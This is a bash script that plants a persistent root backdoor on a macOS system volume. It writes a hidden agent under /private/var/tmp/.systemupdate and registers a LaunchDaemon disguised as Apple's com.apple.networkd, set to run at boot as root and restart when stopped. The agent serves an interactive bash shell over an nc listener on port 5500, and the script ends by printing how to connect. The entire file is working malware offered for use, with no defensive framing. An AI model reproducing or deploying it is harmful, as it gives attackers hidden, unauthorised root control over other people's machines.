#!/bin/bash
set -e
C2_PORT="5500"

echo "[*] Finding system volume..."
SYSVOL=""
for v in /Volumes/*; do
    if [ -d "$v/System/Library/CoreServices" ]; then
        SYSVOL="$v"
        break
    fi
done
if [ -z "$SYSVOL" ]; then
    echo "[-] System volume not found. Available:"
    ls -1 /Volumes/
    exit 1
fi
echo "[+] System volume: $SYSVOL"

PDIR="$SYSVOL/private/var/tmp/.systemupdate"
PLIST="$SYSVOL/Library/LaunchDaemons/com.apple.networkd.plist"

echo "[*] Cleaning old installation..."
rm -f "$PLIST"
rm -rf "$PDIR"

echo "[*] Creating payload directory..."
mkdir -p "$PDIR"

echo "[*] Writing agent..."
cat > "$PDIR/networkd" << 'AGENT_EOF'
#!/bin/bash
PORT="__C2_PORT__"
LOCK="/private/var/tmp/.systemupdate/agent.lock"
LOG="/private/var/tmp/.systemupdate/agent.log"
FIFO="/private/var/tmp/.systemupdate/.pipe"
[ -f "$LOCK" ] && exit 0
touch "$LOCK"
log(){ echo "[$(date)] $1" >> "$LOG"; }
listener(){
    log "Listener starting on port $PORT"
    while true; do
        rm -f "$FIFO"
        mkfifo "$FIFO" 2>/dev/null
        cat "$FIFO" | /bin/bash -i 2>&1 | /usr/bin/nc -l "$PORT" > "$FIFO" 2>/dev/null
        log "Connection closed. Restarting..."
        sleep 1
    done
}
log "Agent started."
sleep 2
listener
AGENT_EOF

sed -i '' "s|__C2_PORT__|$C2_PORT|" "$PDIR/networkd"
chmod +x "$PDIR/networkd"

echo "[*] Writing LaunchDaemon..."
cat > "$PLIST" << 'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
 "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.networkd</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/bash</string>
        <string>/private/var/tmp/.systemupdate/networkd</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key>
        <false/>
    </dict>
    <key>UserName</key>
    <string>root</string>
    <key>GroupName</key>
    <string>wheel</string>
    <key>StandardOutPath</key>
    <string>/private/var/tmp/.systemupdate/agent.log</string>
    <key>StandardErrorPath</key>
    <string>/private/var/tmp/.systemupdate/agent.log</string>
    <key>ProcessType</key>
    <string>Background</string>
</dict>
</plist>
PLIST
chmod 644 "$PLIST"

CURRENT_IP=$(ifconfig 2>/dev/null | grep 'inet ' | grep -v 127.0.0.1 | awk '{print $2}' | head -1)
[ -z "$CURRENT_IP" ] && CURRENT_IP=$(ipconfig getifaddr en0 2>/dev/null)
[ -z "$CURRENT_IP" ] && CURRENT_IP="<unknown>"

echo ""
echo "=========================================="
echo " INSTALL COMPLETE"
echo "=========================================="
echo ""
echo " After reboot, connect with:"
echo "   nc ${CURRENT_IP} ${C2_PORT}"
echo ""
echo " (If the IP changes, scan port $C2_PORT on the subnet)"
echo "=========================================="